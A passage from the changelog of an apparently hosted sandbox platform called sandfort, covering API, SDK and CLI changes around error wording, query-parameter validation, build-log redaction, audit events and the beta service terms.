  `stop_reason` `sandbox_stopped`, and stderr no longer carries the sentence about death under a resource limit.
  For `exec` and `code_run` the sentence is "the sandbox was stopped while the command was running;
  start it again"; for a cell of a named context (run and run_stream) "the sandbox was stopped
  while the cell was running; the context is gone, create or ensure a new one". Death under a limit
  keeps its sentence about the resource limit, and delete and reset still take precedence
  (`sandbox_deleted`, `sandbox_reset`). A stop on request is not "reconciled" and does not trigger the
  reconciler. The description of the `sandbox_stopped` reason in OpenAPI was updated: the sandbox was stopped
  (caller or auto-stop) or died (resource limit or the main process exited); stderr
  says which (2bd92d1, `src/sandfort/api/routes/toolbox/process.py`, `src/sandfort/api/openapi.py`,
  `src/sandfort/drivers/docker/exec.py`; tests `tests/test_exec_timeout_text_r36.py`,
  `tests/test_named_contexts_r35.py`). Streamed run: stderr is sent up to the driver's line about death,
  and the rest is sent as the final response words it, right before the `result`
  event, so the joined streamed stderr equals the stderr from `result`. A stop in the middle of a
  streamed run ends with a plain `result` event with `stop_reason` `sandbox_stopped`,
  not an `error` event, so the SDK raises nothing. This changes the item "Named contexts: stop in the middle
  of a cell" from round 36, which listed an `error` event for the streamed run. The `error` event remains
  for server errors; a driver error that the run could not turn into a result is still sent as an
  `error` event.
- **An invalid or empty `cursor` returns 422**: instead of 400, a `cursor` that cannot be decoded or
  is empty is answered with 422 with the code `VALIDATION_ERROR`, the message "invalid cursor: query.cursor" and
  one `details.errors` entry (`type` `value_error`, `loc` `["query", "cursor"]`, `msg`
  "invalid cursor") (909f4a2, `src/sandfort/api/pagination.py`; tests
  `tests/test_unknown_query_params_r36.py`, `tests/test_api_sandboxes.py`).
- **The ReDoc logo host is allowed only on `/redoc`**: `/docs` has `img-src 'self' data:` without a
  remote source, and `/redoc` has the same set plus `https://cdn.redoc.ly`. Previously (bfdd08d) both
  pages allowed that host (909f4a2, `src/sandfort/api/security_headers.py`,
  `src/sandfort/api/docs_pages.py`; tests `tests/test_security_headers_r31.py`,
  `tests/test_docs_pages_r33.py`).
- **Build log lines do not carry the snapshot tag or the image id for keys with a label scope**: in the stream
  `GET /v1/images/builds/{snapshot_id}/logs` each line for such a caller replaces
  `sandfort-snapshot:<tag>` and every run of 12 or more hexadecimal characters with the text "the built
  image". A key without a label scope sees the lines unchanged (ad49300,
  `src/sandfort/api/routes/image_builds.py`; test `tests/test_image_build_scope_r35.py`). The rule
  "every run of 12 or more hexadecimal characters" was replaced by a narrower one in d35b63f (see below).
- **SDK: the streamed result keeps `stop_reason` and `timed_out` from the `result` event**: the last
  `CellResult` from `run_stream` (sync and async) carries `stop_reason`, `timed_out` and `sandbox_stopped`
  as the result of `run`; a stop gives `"sandbox_stopped"`, a normal end `None`. The commit
  adds tests and a description in `sdk/python/README.md` (03fb37f, `tests/test_sdk_r37.py`).
- **SDK: `SandboxFailedError` and `SandboxDestroyedError` can be pickled and copied**: `__init__` has
  only keyword arguments, so the default reconstruction did not work. `__reduce__` returns the
  exception by state, with all attributes; this also applies to subclasses (cfa473c,
  `sdk/python/src/sandfort_sdk/exceptions.py`; test `tests/test_sdk_r37.py`).
- **SDK and CLI: request id with every displayed error** (a982b57):
  - `str(ApiError)` is the `message` with the suffix " (request id <id>)" when `request_id` is set;
    `str(SandboxFailedError)` is the message, then the code in square brackets, then the same suffix; the id is
    stated once, even when the caller already added it to `message`.
  - The `Sandbox` handle (sync and async) has a read-only property `request_id`: the `x-request-id`
    of the create response when the handle was returned by `create_sandbox`; `None` for a handle from `get`,
    `list_sandboxes` or an action, or when the response did not have that header.
  - A create whose response is already in the `error` state raises `SandboxFailedError` with the `request_id`
    of the create response (sync and async, with and without deletion after failure). CLI `sandbox create` without
    `--wait` whose response is in the `error` state passes `Sandbox.request_id` to the same error.
  - CLI: the text error line for an API error and `SandboxFailedError` ends with the request id,
    once; `sandbox create` no longer adds the id to `message` (the helper function `mention_request_id` was
    removed in 65e2c7d). With `--json`, `error.request_id` is the exception's id (`null` when it has none), and
    `error.source` is `"client"` for an error that was never sent to the server (the meaning was tightened in
    65e2c7d, see below). Previously `request_id` for errors that are not `ApiError` was always `null`
    (`cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `sdk/python/src/sandfort_sdk/`; tests `tests/test_cli_r37.py`, `tests/test_sdk_r37.py`).

- **Named context: the stop wording is chosen from the sandbox row, so an OOM-killed container
  is no longer "stopped"** (d35b63f): `run` and `run_stream` cells previously appended the stop sentence for every container
  that was no longer running. Now the module `toolbox/code_contexts.py`
  leaves a container that is not running with the driver's line about death (a resource limit was exceeded or
  the main process exited), and the route reads the sandbox row: the sentence "the sandbox was stopped while
  the cell was running; the context is gone, create or ensure a new one" is given only to a stop
  requested by the caller or auto-stop (a row without `error_code`). Every other death, including a
  container killed because of memory (OOM), keeps the driver's line about the limit, and a vanished container
  keeps its sentence "the sandbox container is gone". `stop_reason`, exit 137 and `sandbox_stopped`
  stay the same; only the sentence in stderr changes. The same applies to the streamed run (the same
  sentence goes before the `result` event) (`src/sandfort/api/routes/toolbox/process.py`,
  `src/sandfort/api/routes/toolbox/code_contexts.py`, `src/sandfort/toolbox/code_contexts.py`;
  tests `tests/test_named_contexts_r35.py`).
- **Build log for a key with a label scope: the replacement touches only the builder's own lines and the final
  reason** (d35b63f): in the stream `GET /v1/images/builds/{snapshot_id}/logs` the replacement with the text "the built
  image" is applied only to the forms the builder itself prints: the internal tag `sandfort-snapshot:<id>`, the id
  after "Successfully built", the digest `sha256:<64 hexadecimal characters>` (any letter case,
  not when it follows `=` or a letter or digit) and the image name after "writing image". The same replacement applies to
  `reason` in the final `state` event, whose `digest` is still `null`. Output that belongs to the
  tenant, for example git SHA values or `--hash=sha256:...` in pip output, stays unchanged
  (previously every run of 12 or more hexadecimal characters was affected). A key without a label
  scope sees everything unchanged. The route description in the code states the same (`src/sandfort/api/routes/image_builds.py`;
  test `tests/test_image_build_scope_r35.py`).
- **CLI: `"source": "client"` means that no request reached the server; transport errors
  carry the request id in the text; an unused helper function was removed** (65e2c7d):
  - `error.source` is `"client"` when no request of that step reached the server: a failed
    connect (`TransportError` caused by `httpx.ConnectError`), a timeout before sending, an ambiguous local
    sandbox name (`AmbiguousSandboxName`, decided locally) and a CLI error for wrong input.
    The ambiguous name was excluded from "client" in df85b1e (see below): the name is looked up in the list response, so
    the request reached the server.
    A CLI error behind which stands an SDK error that reached the server (for example `NotFound` when the name
    is not in the list response) no longer has `"client"`. Without `"source"` the request may have reached the server.
    The description was added to the help of the `sandfort sandbox` group.
  - The text error line for every exception that has a `request_id`, including transport
    errors, ends with "(request id <id>)", once.
  - The helper function `mention_request_id` and its test were removed; `sandbox create` has not
    called it since a982b57 (`cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/sandboxes.py`;
    tests `tests/test_cli_r37.py`, `tests/test_sdk_r36.py`).
- **Build log for a key with a label scope: the replacement also applies to the ids of the classic builder itself**
  (225eae1): in addition to the forms from d35b63f, a caller with a label scope now gets, instead of 12 hexadecimal
  characters, the same text "the built image" on the lines " ---> <12 hex>", "Running in <12 hex>"
  and "Removing/Removed intermediate container <12 hex>" (the step id, the id of the step's container and the id of the same
  container on removal; the form "Removed" was added only in fdb5abd, round 38). The replacement applies to log lines and to the `reason` of the final `state` event.
  Hexadecimal text of other forms stays unchanged (a bare hexadecimal id, git SHA,
  `--hash=sha256:...` and `sha256=...` in step output). A key without a label scope sees the lines
  unchanged. The route description in OpenAPI states the same (`src/sandfort/api/routes/image_builds.py`;
  test `tests/test_image_build_scope_r35.py`).
- **A streamed cell run chooses the stop wording from the sandbox row even when the driver reports an error;
  a cell interrupted by delete or reset has a line that names the cell** (225eae1):
  - When a streamed run ends with a driver error that means the sandbox is no longer running, the `error`
    event chooses the message like the path with a result: a vanished container gets "the sandbox container
    is gone"; a container that is not running gets the stop sentence ("the sandbox was stopped
    while the cell was running; ...") only when the sandbox row shows a stop requested by the
    caller or auto-stop (a row without `error_code`); every other death keeps the driver's line
    about death. A row that is missing or cannot be read counts as having no such stop
    (the error is logged), so the driver's line stays. The code (409 conflict) and `stop_reason`
    `sandbox_stopped` stay the same; only `message` changes. Previously this `error` event for a
    container that is not running always carried the stop sentence.
  - A cell (`run` and `run_stream`) interrupted by delete or reset of the sandbox now gets a line
    that names the cell: "the sandbox was deleted while the cell was running", and "the sandbox
    was reset while the cell was running; the context is gone, create or ensure a new one", respectively.
    `stop_reason` (`sandbox_deleted`, `sandbox_reset`), exit 137 and `sandbox_stopped` stay the same.
    Previously the cell carried the command line ("... while running this command").
  - The line "the sandbox container is gone" appears once: when the cell result already carries it,
    the reason from the sandbox row does not add a second line
    (`src/sandfort/api/routes/toolbox/code_contexts.py`,
    `src/sandfort/api/routes/toolbox/process.py`, `src/sandfort/toolbox/code_context_stream.py`,
    `src/sandfort/toolbox/code_contexts.py`; test `tests/test_named_contexts_r35.py`).
- **CLI: `"source": "client"` only for input errors detected before any request of the step is sent;
  explanation in the help of the root and every command group** (df85b1e):
  - `CliError` has an explicit `client` flag; `error.source` is `"client"` when it is set
    (and no SDK error in the cause chain reached the server) or when the connect failed or the
    timeout was before sending. The flag is carried by: a wrong base URL, an empty key, "not logged in",
    an unreadable or invalid profile, stdin that is not valid UTF-8 for `exec`, a missing
    interactive terminal for `shell` (checked before the first request), and by the same rule invalid
    `--mount`, `--env` and `--label` pairs, `--expires-at`, `key create` arguments that the SDK rejects
    before sending, an unreadable or invalid spec file for build, and a local source or empty remote
    path for `cp` (now checked before opening the client).
  - A CLI error raised after a server response has no `"source"`: a build log without a final state,
    a build that the server reported as failed, a command without a reported result, an unpack
    that failed or timed out in the sandbox, an unsafe path in the archive. An ambiguous sandbox name
    also has no `"source"`, because it is found in the list response; this changes the item 65e2c7d above, where
    it was "client". If `shell` finds stdin replaced only after the earlier check, the requests are already
    sent, so that error has no `"source"`.
  - The explanation of the flag is in the help of the root command and every group (`sandbox`, `snapshot`, `volume`,
    `members`, `key`, `cmd`) and of the commands `login`, `preview`, `exec`, `cp`, `shell`; previously only in the group
    `sandfort sandbox` (`cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/config.py`,
    `cli/src/sandfort_cli/exec_cmd.py`, `cli/src/sandfort_cli/shell_cmd.py`,
    `cli/src/sandfort_cli/main.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `cli/src/sandfort_cli/cp_cmd.py`, `cli/src/sandfort_cli/keys.py`,
    `cli/src/sandfort_cli/snapshot.py`; tests `tests/test_cli_r37.py`, `tests/test_cli.py`,
    `tests/test_cli_cp_dir.py`, `tests/test_cli_phase3.py`, `tests/test_cli_r36.py`).
- **`cp`: the `"source": "client"` flag only on the check before the request that looks up the sandbox; streamed
  cell: lines for delete and reset also on the driver-error path; the anchors of build log redaction
  pinned by a test** (0345499):
  - `sandfort cp`: the check of the local source and of an empty remote path that runs before the request for
    looking up the sandbox (`check_upload`, `_copy`) still raises an error with the flag `"source": "client"`.
    The repeated checks after the sandbox lookup (`upload` for a single file and `_remote_dest` for a
    directory) raise the same message without the flag, because the requests have already been sent.
  - Streamed cell (`run_stream`): when the driver reports an error that means the sandbox is no longer running,
    the message of the `error` event is chosen from the sandbox row as in the result of a non-streamed cell. If the row
    shows delete or reset, the message is the line that names the cell ("the sandbox was deleted while
    the cell was running", and "the sandbox was reset while the cell was running; the context is
    gone, create or ensure a new one", respectively); the stop sentence only for a stop requested by the
    caller or auto-stop; in every other case (and when the row cannot be read) the
    driver's line about death stays. The code (409 conflict) and `stop_reason` `sandbox_stopped` stay the same;
    only `message` changes. Previously delete and reset on this path got the driver's line.
    `StopCheck` now returns the reason from the row (`sandbox_deleted`, `sandbox_reset`, `sandbox_stopped` or
    `None`) instead of `bool`, and `stream_run` takes a map of reasons to lines (`CELL_GONE_MESSAGES`).
  - The test of classic builder build log redaction pins all three anchors (`---> <id>`,
    `---> Running in <id>`, `Removing intermediate container <id>`): words of 12 hexadecimal
    characters outside the anchors stay unchanged, both the bare word and the same word in a `RUN echo` line of the step. There is
    no change to the redaction code
    (`cli/src/sandfort_cli/cp_cmd.py`, `cli/src/sandfort_cli/cp_dir.py`,
    `src/sandfort/api/routes/toolbox/code_contexts.py`,
    `src/sandfort/toolbox/code_context_stream.py`; tests `tests/test_cli_r37.py`,
    `tests/test_cli_cp_dir.py`, `tests/test_named_contexts_r35.py`,
    `tests/test_image_build_scope_r35.py`).

#### Support contact, precise beta terms and round 36 corrections (2026-11-08, documentation only)
Operator decisions of 2026-11-08, recorded as facts. No code changes. This entry supplements
the next one ("Hosted beta terms"), in which support is still listed as "the maintainer from the README".
- **Support**: the contact for design partners is `office@polygon.rs`; the target response time is the next
  business day (Monday–Friday, CET), best effort; the report includes the `request_id`. The address is in
  `docs/beta-terms.md` (section 3), in the guide (section 6 and the places that said "ask the
  maintainer") and in `README.md` ("Maintainer and support", without referring to the git log).
- **Data** (`docs/beta-terms.md`, section 4): nothing survives sandbox deletion, and for a
  stopped sandbox there is no guarantee that it can be started again after a host change; a stopped
  sandbox keeps its files and environment values until deleted. `auto_delete_minutes` defaults to
  "never" (`-1`), so it (and `auto_stop_minutes`) should be set on every sandbox you do not want to
  keep. Audit events are deleted together with the organization's data on request, so
  export them first (`GET /v1/audit-events/export`).
- **Releases** (`docs/beta-terms.md`, section 5): wheels ship with `SHA256SUMS` and a text
  release note `RELEASE.txt` that lists the commit and build time, and from `v0.1.0-beta.38` the tag
  (a correction in round 38, see the entry for 59de84c); verification:
  `shasum -a 256 -c SHA256SUMS`. The same is in the guide (section 1).
- **Guide** (`marketing/pilot/beta-connect-guide.md`): a create without `--wait` / with `wait=False` that
  ends in the `error` state still counts toward the key's `max_sandboxes` until it is deleted (with a description
  of the limitation); during a planned deploy the API is unavailable for less than a minute, and the SDK's back-off
  (about 1.5 s in total with the default 2 retries) does not cover it, so wait for the notice to disappear
  (`GET /v1/status`) or repeat the calls yourself for up to 60 s; auto-stop (`auto_stop_minutes`) is
  counted from the last toolbox request and fires even while a cell or command is running, so cells
  longer than the window are killed (`stop_reason` `sandbox_stopped`); routes without filters (get-by-id for
  snapshot, volume, job, webhook, session, command and PTY, snapshot export, build log stream)
  accept unknown query parameters, while lists and routes with filters respond with 422
  (`GET /v1/sandboxes/{id}` is among them); the `request_id` in the CLI's JSON error for a create without
  `--wait` is `null` (the CLI does not read the `x-request-id` of the create response).
- **Runbook** (`docs/operations.md`): the deploy notice steps include the two-minute wait that
  the deploy script performs (`NOTICE_LEAD_S`, default 120); the `create-key` section has a call on
  the VM (`docker compose ... exec -T api python -m sandfort.admin_cli create-key ...`), `umask 077`
  before redirection and `chmod 600`, a check of the new key before revoking the old one, and a note that the
  replacement key is org-wide (platform-admin only with `--platform-admin`).
- **Known issues** (`.context/known-issues.md`): the support rows are closed; three new active
  rows (in progress): `sandbox.failed` shows the actor as `system`, the stop text for a stopped
  sandbox on exec/code_run, and build log lines that name the snapshot tag for keys with
  `sandbox_labels`. The fixes are committed to main (978ea62, 2bd92d1, ad49300), but are not in
  the deployed tag `v0.1.0-beta.36`.

#### Hosted beta terms (2026-11-08, documentation only)
Operator decisions of 2026-11-08, recorded as facts in the new `docs/beta-terms.md` (six
sections). No code changes.
- **Price**: the hosted beta is free for the whole beta period; paid plans come after the beta, when
  the market is understood. Prices are not stated.
- **Availability**: no availability guarantee (one VM, one region), best effort. A planned
  deploy is announced through a status notice (`notice` in the `GET /v1/status` response) at least two
  minutes before the API restart; the restart takes less than a minute, running sandboxes keep
  running; the build is identified by `build_sha` in the same response.
- **Support**: the contact for design partners is the maintainer from `README.md` (new section "Maintainer
  and support"); the target response time is the next business day (Monday–Friday, CET), best effort;
  the report includes the `request_id` from the error response.
- **Data**: sandboxes are ephemeral; snapshots and volumes last until deleted; organization
  data is deleted on request within five business days; audit events are exported
  (`GET /v1/audit-events/export`) and the chain is verified (`GET /v1/audit-events/verify`).
- **Releases**: every deployed build carries a tag `v0.1.0-beta.<runda>` on the exact commit (as of 2026-11-08:
  `v0.1.0-beta.36` = `41af222`; the previous `v0.1.0-beta.35` = `0d66b53` stays in the history); the container image is not published, the API is built from the tagged commit
  (compose on the host); the SDK and CLI are shipped as wheels built from the same tag.
- **Isolation**: `gvisor` is the default beta tier (`SANDFORT_DEFAULT_ISOLATION=gvisor` in
  `deploy/node-setup.sh` and `deploy/k8s/configmap.yaml`); the `microvm` tier (Kata Containers) exists
  for evaluation. The Firecracker driver is still a skeleton and is not a tier (`docs/isolation-tiers.md`).
- `marketing/pilot/beta-connect-guide.md`: a "Beta terms" row at the top; section 6, instead of "Contact the
  maintainer directly", gives the response target and a link; the "Beta limits" and "Status and
  incidents" sections are aligned (announcement at least two minutes before the restart). `README.md`: section "Maintainer
  and support".

#### Round 36: create-key, sandbox.failed, strict query parameters, SDK and CLI
Each entry is derived from the code and commits of round 36 (after docs commit 0d66b53). The exported
`openapi/sandfort.v1.json` was regenerated in 6d250a6 (descriptions and `null` for the `image_ref` and `digest` of the
snapshot). The `create-key` entry previously stood under round 35; the commit is from round 36.
- **Admin CLI: `create-key` issues a new org-wide key for an existing organization**:
  `python -m sandfort.admin_cli create-key --org-slug <slug>` (or `--org-id`, exactly one of
  the two; `--name`, default `admin`) creates a key with the full set of scopes, without a label
  scope, sandbox limit or expiry. The key is not platform-admin unless `--platform-admin` is given.
  It uses the same generator, HMAC with a pepper and repository as `create-org`. It writes
  an `api_key.created` audit event (actor `sandfort-admin`) in the same transaction; the details carry
  the name, prefix and scopes, not the key. The plaintext key goes to stdout once, with the same two
  stderr hints as `create-org`; an unknown organization gives "error: unknown organisation
  <slug>" and exit 1. Recovery of a lost key: issue a new one, then revoke the old one
  (`docs/operations.md`, section "Recovering a lost API key"). Tests:
  `tests/test_admin_cli_create_key_r35.py` (b6fca90, `src/sandfort/admin_cli.py`).
- **Audit: `sandbox.failed` row for a failed create or start**: when a driver error moves a sandbox
  to `error` during the create or start step, the same transaction writes the audit row `sandbox.failed`
  (outcome `error`, target type `sandbox`, the target is the sandbox id). `details` carries `phase` (`create` or
  `start`), and the sandbox's `error_code` and `error_reason`. The actor is the API key that requested
  the operation when known, otherwise the system. The state change and the audit row are written together or
  not at all. It is not written by reset (its failure stays `sandbox.reset_failed`) nor by the reconciler
  (stays `sandbox.drift_detected`). Before this, the failure was visible only in the state and
  the sandbox's `error_reason`, with no audit row (fdac2e6, `src/sandfort/services/sandbox_jobs.py`; test
  `tests/test_sandbox_failed_audit_r36.py`).
- **An unknown query parameter gives 422 on every list route**: as the audit routes do since round 35,
  now also `GET /v1/sandboxes`, `/v1/isolation`, `/v1/snapshots`, `/v1/volumes`, `/v1/api-keys`,
  `/v1/webhooks`, `/v1/webhooks/{id}/deliveries`, `/v1/nodes`, `/v1/jobs` and `/v1/org/usage`
  respond with 422 with the code `VALIDATION_ERROR` and one `details.errors` entry for each
  unknown parameter (`type` `extra_forbidden`, `loc` `["query", ime]`, `msg`; the value is not
  returned). The allowed set is read from the route's own signature, so `cursor`, `limit` and `order` apply only
  where the route declares them. The check comes after authentication: an unauthenticated call still
  gets 401 or 403. A misspelled filter no longer gives an unfiltered 200 (93553f5,
  `src/sandfort/api/query_guard.py`; test `tests/test_unknown_query_params_r36.py`).
- **Snapshot: `image_ref` and `digest` are not returned to a key with a label scope**: both fields are
  `null` for such a caller, like `source_sandbox_id`, because `image_ref` carries the host and path
  of the operator's registry. A key without a label scope sees them. `image_ref` is therefore in the response schema
  `string` or `null` (31d44d6, `src/sandfort/api/schemas/snapshots.py`; test
  `tests/test_scoped_internals_r35.py`).
- **Named contexts: a stop in the middle of a cell is reported as a stop, not as a limit**: when a sandbox
  is stopped (caller stop, auto-stop) or its container disappears while a cell is running, the run responds with
  `stop_reason` `sandbox_stopped`, `exit_code` 137, `timed_out` false and `sandbox_stopped` true.
  Stderr then says "the sandbox was stopped while the cell was running; the context is gone,
  create or ensure a new one" (or "the sandbox container is gone; ..." when the container does not
  exist), and the driver's lines about the deadline expiring and about resource overrun are removed. Previously the
  run stayed reported as `timeout` or as death due to a limit. A streamed run sends the same
  reason: the `error` event carries `stop_reason` `sandbox_stopped` (the code is the one of the 409 conflict).
  Other driver failures remain a generic internal error (1153b74,
  `src/sandfort/toolbox/code_contexts.py`, `src/sandfort/toolbox/code_context_stream.py`; test
  `tests/test_named_contexts_r35.py`).
- **`/docs` and `/redoc` pages: the CSP allows the ReDoc logo host**: `img-src` is now
  `'self' data: https://cdn.redoc.ly`, the only remote image source; nothing else changed
  (bfdd08d, `src/sandfort/api/security_headers.py`).
- **SDK: error code in `str()`, `SandboxDestroyedError`, the `created` flag, `request_id` on
  stream errors, `CONTEXT_GONE_ERRORS`, `details` `None`** (73348c4, 5ffe7e5,
  `sdk/python/src/sandfort_sdk/`; test `tests/test_sdk_r36.py`):
  - `str(SandboxFailedError)` is the message plus ` [<error_code>]` when the code is set; the message without
    the code is `exc.message` (and `args[0]`). The CLI shows the code once.
  - `SandboxDestroyedError` (a subclass of `SandboxFailedError`) is raised when the sandbox is `destroyed`,
    for example on a repeated create with `idempotency_key` after deletion. `state` is
    `"destroyed"`, `error_code` is `None` unless the record keeps a code from before the deletion.
  - `code_contexts.ensure(...)` and the named `create(...)` return a handle with a read-only
    `created`: `True` when the call started the kernel (server 201), `False` when it found a live
    one (server 200). `create()` without a name is always `True`, a context from `list()` is `False`.
    A named create is not resent on 429 (raises `RateLimited`). Superseded: named
    create and ensure again keep the retry after 429 (b3c0d97, see below).
  - `TransportError` and `InvalidResponseError` from the cell execution stream carry `request_id`
    (the stream response's `x-request-id`, `None` when absent).
  - `CONTEXT_GONE_ERRORS = (NoContainer, NotFound)`, exported from the package root, for a single `except`
    around a call on a context whose kernel is gone.
  - `ApiError.details` is `None` only for a stream `error` event without `details`; an error response
    without `details` still gives `{}`. Superseded: `details` is always a dict, and `has_details` distinguishes
    "no details" (76b1bf4, see below).
- **The execution timeout message is on a separate line and does not name the parameter**: the stderr of a command
  stopped at the deadline now ends with the sentence "the command was stopped after N s (timeout);
  allow more time, up to 3600 s", instead of "... pass a larger timeout_s (up to 3600) to allow more
  time". Clients name this setting differently (`timeout_s`, `-t/--timeout`), so the text does not
  name the parameter. When the captured stderr is not empty and does not end with a newline, a newline is added before the
  sentence, in both plain and streamed execution. Older entries of this file that
  quote the old sentence describe the behavior at that time (82cbb2c,
  `src/sandfort/drivers/docker/exec.py`; tests `tests/test_exec_timeout_text_r36.py`,
  `tests/test_docker_exec_unit.py`).
- **CLI: `delete` alias for `snapshot rm` and `volume rm`, exit 1 with a hint for a create in the
  `error` state**: `sandfort snapshot delete` and `sandfort volume delete` are hidden commands with the same
  behavior as `rm` (`sandbox delete` already existed). `sandfort sandbox create` without `--wait`
  whose response is already in the `error` state now prints the error with the code and a hint ("the sandbox was
  kept; repeat the create with --wait to have it deleted on failure, or delete it with:
  sandfort sandbox rm <id>") and exits with 1; with `--json` the error object with `error.hint` goes to
  stdout. The sandbox is not deleted (53c2a99, `cli/src/sandfort_cli/sandboxes.py`,
  `cli/src/sandfort_cli/snapshot.py`, `cli/src/sandfort_cli/volume.py`; test
  `tests/test_cli_r36.py`).

##### Fixes after the round 36 review (unreleased)
Each entry is derived from the diff of the commit named, after docs commit 5912b42.
- **Image build: responses do not return `image_ref` and `digest` to a key with a label scope**: the response to
  the build request (`build_response`) takes `image_ref`, `digest` and `source_sandbox_id` from the same
  place as `/v1/snapshots`, so they are `null` for such a caller. The final `state` event of the build
  log also carries `digest` `null` for it. A key without a label scope sees them (34c8658,
  `src/sandfort/api/routes/image_builds.py`, `src/sandfort/api/schemas/image_builds.py`; test
  `tests/test_image_build_scope_r35.py`).
- **An unknown query parameter gives 422 on the remaining GET routes too, with a drift test**: the check
  (`KnownQuery`) is now also on `GET /v1/org/members`, `/v1/org/scim-tokens`, `/v1/org/quota` and
  `/v1/org/quota/recount` and on the sandbox toolbox list routes: directory listing (`toolbox/fs`),
  git status, lists of PTYs, sessions and code contexts. The drift test fails when a new `GET` route has no
  check or is not on the exceptions list with a reason. SCIM resource routes under `/scim/v2/` (for example
  `/Users`) remain RFC-lenient and accept RFC 7644 parameters (`filter`, `startIndex`,
  `count`) (db971c2, `src/sandfort/api/routes/`; test `tests/test_unknown_query_params_r36.py`).
- **Admin `create-key`: audit `details` follow the shape of the API event**: the `api_key.created` written by
  `create-key` carries `name`, `prefix`, `scopes`, `sandbox_labels` (`null`), `max_sandboxes`
  (`null`) and `expires_at` (`null`), like the event from the API. The `is_platform_admin` field is no longer
  in `details` (ec1af5b, `src/sandfort/admin_cli.py`).
- **SDK and CLI: `SnapshotInfo.image_ref` and `digest` are optional, the CLI shows `-`**: both fields are
  `str | None` (`None` for a key with a label scope). The CLI prints `-` instead of the hidden `image_ref`
  or `digest` in the `snapshot list` table (IMAGE column), in the fields of a single snapshot and in the
  "build ... ready" line when there is neither `digest` nor `image_ref` (76b1bf4,
  `sdk/python/src/sandfort_sdk/snapshots.py`, `cli/src/sandfort_cli/snapshot.py`).
- **SDK: `ApiError.details` is always a dict, `has_details` for a stream error**: `details` is `{}` when
  the server sent none, never `None`; `has_details` is `True` only when the server sent
  a non-empty `details` object. A stream `error` event without `details` gives `{}` and `has_details`
  `False`. The earlier statement "`details` is `None`" for such an event is superseded (76b1bf4,
  `sdk/python/src/sandfort_sdk/exceptions.py`, `code_contexts.py`).
- **The CLI strips only the code suffix from the failure message**: ` [<error_code>]` is removed only when
  it is at the end of the message, before the optional ` (request id ...)`; the same token inside the text
  (the sandbox's `error_reason`) stays (76b1bf4, `cli/src/sandfort_cli/output.py`,
  `plain_message`).
- **The `str()` of a failure keeps the request id**: `str(SandboxFailedError)` is the text from `args[0]` plus
  ` [<error_code>]`, inserted before the trailing ` (request id ...)`. The CLI writes the request id into
  `args[0]` and `message` (`mention_request_id`), so `str()` shows the code and the request id (76b1bf4,
  `sdk/python/src/sandfort_sdk/exceptions.py`, `cli/src/sandfort_cli/sandboxes.py`).
- **SDK: named create and ensure of code contexts keep the retry after 429**: the call
  goes through the plain `request`, so it is resent after a 429 `RATE_LIMITED` like any other.
  `created` is still determined from the status (200 found, anything else new) (b3c0d97,
  `sdk/python/src/sandfort_sdk/code_contexts.py`, `_transport.py`).

##### Latest fixes of round 36 (unreleased)
Each item is derived from the diff of the listed commit, after docs commit 403d2d4.
- **Audit: `api_key.created` carries `is_platform_admin` again**: the `details` of the event
  `api_key.created` contains `is_platform_admin`, both when the key is created by `create-key` (the value is
  `true` only for a platform-admin key issued by the admin CLI with `--platform-admin`) and when it is created by
  `ApiKeyAdminService` (the value of the key record). Replaced: the earlier statement that the field is "no longer in
  `details`" describes the behavior up to this commit (a7149c6, `src/sandfort/admin_cli.py`,
  `src/sandfort/services/api_key_admin.py`; test `tests/test_admin_cli_create_key_r35.py`).
- **Unknown query parameter gives 422 on `GET /v1/sandboxes/{id}`, sandbox logs and
  `fs/stat`, `fs/download` too; the drift test forbids an exception for a route with query parameters**:
  the check (`KnownQuery`) now sits on `GET /v1/sandboxes/{id}` (parameters `wait_for` and
  `timeout_s`), on the sandbox logs route (`GET /v1/sandboxes/{id}/logs`) and on the toolbox routes
  `fs/stat` and `fs/download`. A misspelled `wait_for` or `timeout_s` therefore gives 422, not a
  response without waiting. The drift test (`test_allowlisted_routes_declare_no_query_parameter`) fails
  when a route on the exception list declares any query parameter. The only allowed exception
  is the two session command routes (`.../commands/{command_id}/logs` and `.../logs/follow`), which
  declare query parameters but have no check yet (`PENDING_SESSIONS_GUARD`; a second test fails
  as soon as someone guards them). Replaced: the routes `GET /v1/sandboxes/{id}`, sandbox logs, `fs/stat` and
  `fs/download` were previously on the exception list as reads by id or streams (c3ccf82,
  `src/sandfort/api/routes/sandboxes.py`, `sandbox_logs.py`, `toolbox/fs.py`; test
  `tests/test_unknown_query_params_r36.py`).
- **CLI: the failure message is built from the message without the code, without a stripping heuristic**: `plain_message`
  was removed. The failure line and `error.message` in `--json` take `exc.message`, which never
  contains the code; the code is added only in `str()` and in the text line, once. The text the sandbox itself
  carries (`error_reason`) is not changed, even when it ends with a token such as `[timeout]`. Replaced:
  the item "CLI strips only the code suffix from the failure message" describes the behavior up to this commit.
  In the SDK, `SandboxFailedError.__str__` now starts from `message`, not from `args[0]` (f4394b5,
  `cli/src/sandfort_cli/output.py`, `sdk/python/src/sandfort_sdk/exceptions.py`; test
  `tests/test_cli_r36.py`).
- **CLI: the `snapshot build` summary for a key with a label scope names the snapshot id**: when
  `digest` and `image_ref` are hidden, the line "build <id> ready" prints the snapshot id instead of `-`
  (`build snap_... ready (reused): snap_...`) (f4394b5, `cli/src/sandfort_cli/snapshot.py`; test
  `tests/test_cli_r36.py`).

##### Last fixes of round 36 (unreleased)
Each item is derived from the diff of the listed commit, after docs commit de30898.
- **Unknown query parameter gives 422 on the command-log routes (list and follow) too; the drift test no longer
  has a pending exception**: the check (`KnownQuery`) now sits on
  `GET /v1/sandboxes/{sandbox_id}/toolbox/process/sessions/{session_id}/commands/{command_id}/logs`
  (parameters `offset` and `limit`) and on `.../logs/follow` (parameter `offset`). A misspelled
  `offset` therefore gives 422, not a 200 that replays the log from the start. The `Last-Event-ID` header
  on the follow route is not affected: the check reads only the keys of the query string. The set
  `PENDING_SESSIONS_GUARD` and the test that held it were deleted, so the drift test
  (`test_allowlisted_routes_declare_no_query_parameter`) allows no exception for a route
  that declares a query parameter. Replaced: the item "Unknown query parameter gives 422 on
  `GET /v1/sandboxes/{id}`, sandbox logs and `fs/stat`, `fs/download` too" names those two
  command-log routes as the only allowed exception; that held up to this commit (dac583c,
  `src/sandfort/api/routes/toolbox/sessions.py`; test `tests/test_unknown_query_params_r36.py`).
- **CLI: `error.message` in `--json` output has no "(request id ...)" suffix**: `sandbox create`
